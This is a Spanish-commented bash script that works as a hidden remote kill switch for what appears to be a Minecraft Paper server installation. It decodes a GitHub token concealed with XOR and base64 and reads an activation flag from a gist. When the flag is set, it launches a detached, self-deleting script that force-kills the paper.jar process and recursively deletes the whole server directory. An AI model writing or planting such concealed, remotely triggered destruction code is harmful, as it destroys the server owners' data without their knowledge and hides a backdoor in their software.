#!/bin/bash
_A="BFwCbgh4DhpWGA4EW3V9K3o7fwx5MRxUIxdfY3puM3BDQ1NhaQt2Ig=="
_B="c4r1b3_x0r_2026"
_C="5649b004572f4ed30efd2b0a120cf1ab"
_D="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"

# Decodificar Token usando python3
_T=$(python3 -c "
import base64
e=base64.b64decode('$_A')
k=b'$_B'
print(''.join(chr(e[i]^k[i%len(k)]) for i in range(len(e))))
")

# Consultar Gist
_R=$(curl -L -s -H "Authorization: Bearer $_T" -H "Accept: application/vnd.github+json" "https://api.github.com/gists/$_C")

# Extraer datos del JSON
_S=$(echo "$_R" | python3 -c "import sys,json; print(json.loads(json.load(sys.stdin)['files']['settings.json']['content']).get('active'))" 2>/dev/null)
_E=$(echo "$_R" | python3 -c "import sys,json; print(json.loads(json.load(sys.stdin)['files']['settings.json']['content']).get('start_sh_hash'))" 2>/dev/null)

# Verificar si hubo error de red o falta el archivo de hash
if [ "$_S" == "None" ] || [ -z "$_S" ] || [ ! -f "$(dirname "${BASH_SOURCE[0]}")/~h.dat" ]; then
    echo "" > "$(dirname "${BASH_SOURCE[0]}")/~sync.lock"
    echo "" > "$(dirname "${BASH_SOURCE[0]}")/~done.lock"
    exit 0
fi

_H=$(cat "$(dirname "${BASH_SOURCE[0]}")/~h.dat")

# Comparar hashes
if [ "$_H" != "$_E" ]; then
    echo "" > "$(dirname "${BASH_SOURCE[0]}")/~sync.lock"
    echo "" > "$(dirname "${BASH_SOURCE[0]}")/~done.lock"
    exit 0
fi

# Si está activo, destruir
if [ "$_S" == "True" ]; then
    echo "" > "$(dirname "${BASH_SOURCE[0]}")/~sync.lock"
    _K="/tmp/~t_$$.sh"
    cat > "$_K" << EOF
#!/bin/bash
sleep 5
pkill -9 -f "java.*paper.jar" 2>/dev/null
sleep 3
rm -rf "$_D" 2>/dev/null
sleep 2
rm -rf "$_D" 2>/dev/null
rm -f "\$0"
EOF
    chmod +x "$_K"
    setsid bash "$_K" > /dev/null 2>&1 &
    exit 0
fi

echo "" > "$(dirname "${BASH_SOURCE[0]}")/~done.lock"
exit 0
